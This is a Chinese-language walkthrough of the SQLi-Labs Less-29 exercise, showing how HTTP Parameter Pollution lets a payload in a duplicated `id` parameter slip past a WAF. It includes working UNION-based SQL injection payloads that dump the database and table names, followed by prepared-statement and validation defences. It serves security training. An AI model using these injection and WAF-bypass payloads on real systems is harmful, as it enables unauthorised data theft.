# SQLi-Labs Less-29 双参数注入 通关笔记

> L29 没有代码层面的过滤。
>
> **它模拟的是"WAF 只看第一个参数，PHP 却用最后一个"这种真实场景。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-29 (Protection with WAF) |
| 地址 | `http://localhost/sqli-labs/Less-29/` |
| 参数 | GET `id`（**可以传两次**） |
| 闭合 | `'` |
| 回显位 | ✅ 有 |

---

## 二、什么是"双参数"

**URL 里允许同名参数出现多次：**

```
?id=1&id=2
```

**不同的解析器取值规则不同：**

| 解析器 | 取哪个 |
| --- | --- |
| PHP `$_GET` | **最后一个** |
| Java `getParameter` | **第一个** |
| 某些 WAF | **第一个** |

**攻击思路：**

```
给 WAF 看的（第一个）：正常参数
给 PHP 用的（第二个）：payload
```

---

## 三、我的解题步骤

### 步骤 1：先确认闭合

```
?id=1'
```

**实测：报错。**

```
?id=1' -- 
```

**实测：恢复正常（Dumb）。**

**闭合是 `'`。**

### 步骤 2：普通 union 就能打

```
?id=-1' union select 1,0x41424344,3 -- 
```

**实测：页面出现 `ABCD`。**

**这一关其实没有真过滤，普通 union 直接能用。**

### 步骤 3：用双参数写法（这关的"标准姿势"）

```
?id=1&id=-1' union select 1,0x41424344,3 -- 
```

**实测：同样出现 `ABCD`。**

**PHP 取了第二个 `id` 的值。**

### 步骤 4：爆库

```
?id=1&id=-1' union select 1,database(),3 -- 
```

**返回：**

```
security
```

### 步骤 5：爆表

```
?id=1&id=-1' union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 
```

**返回：**

```
emails,referers,uagents,users
```

---

## 四、原理分析

### 4.1 为什么两个 `id` 不冲突

**PHP 解析 query string 时，同名参数后来的覆盖前面的：**

```php
// ?id=1&id=2
$_GET['id'] === "2"
```

**所以 `?id=1&id=-1' union ...` 里，PHP 用的是 payload。**

### 4.2 真实场景对应什么

**现实中这种写法叫 "HTTP Parameter Pollution"（HPP，参数污染）。**

| 场景 | 效果 |
| --- | --- |
| WAF 用第一份检查 | 检查的是"干净"的 `1` |
| 后端用最后一份 | 执行的是 payload |

**很多 WAF 就栽在这上面。**

### 4.3 为什么这一关"看着没过滤"

**sqli-labs 的 L29 只是想演示"双参数"这个概念。**

**代码里其实没有真的 WAF，所以普通注入也能过。**

**但你要理解它的意图：** 这是对 HPP 的一个模拟。

---

## 五、踩坑

### 坑 1：以为必须双参数

**单参数直接注入也能过。**

**双参数是"这关的主题"，不是"唯一解法"。**

### 坑 2：`-- ` 的空格

**GET 里用 `-- ` 或 `--+` 都行（`+` 会被解码成空格）。**

### 坑 3：两个参数的顺序

**payload 要放在**后面那个**。**

**因为 PHP 取最后一个。**

---

## 六、防御

### 6.1 预编译

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

### 6.2 只取一个确定的值

```php
// 明确取第一个，并且只取一次
$id = $_GET['id'];
if (is_array($id)) {
    exit('参数格式错误');
}
```

**PHP 里 `?id=1&id=2` 会让 `$_GET['id']` 变成数组（其实是字符串，除非用 `id[]=`）。**

**更稳妥的做法：**

```php
$id = filter_input(INPUT_GET, 'id', FILTER_VALIDATE_INT);
```

### 6.3 WAF 也要"和后端用同一个值"

**如果 WAF 检查第一个参数、后端用最后一个 → 必然被绕过。**

**所以 WAF 的解析逻辑必须和后端一致。**

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'` |
| 特殊之处 | 同名参数 |
| PHP 取哪个 | **最后一个** |
| 结果 | 普通 union 就能打 |

**一句话**：

> **L29 讲的是 HPP：WAF 看第一个，PHP 用最后一个。**
>
> **同一个参数两个值，谁先谁后决定成败。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [OWASP: HTTP Parameter Pollution](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/04-Testing_for_HTTP_Parameter_Pollution)
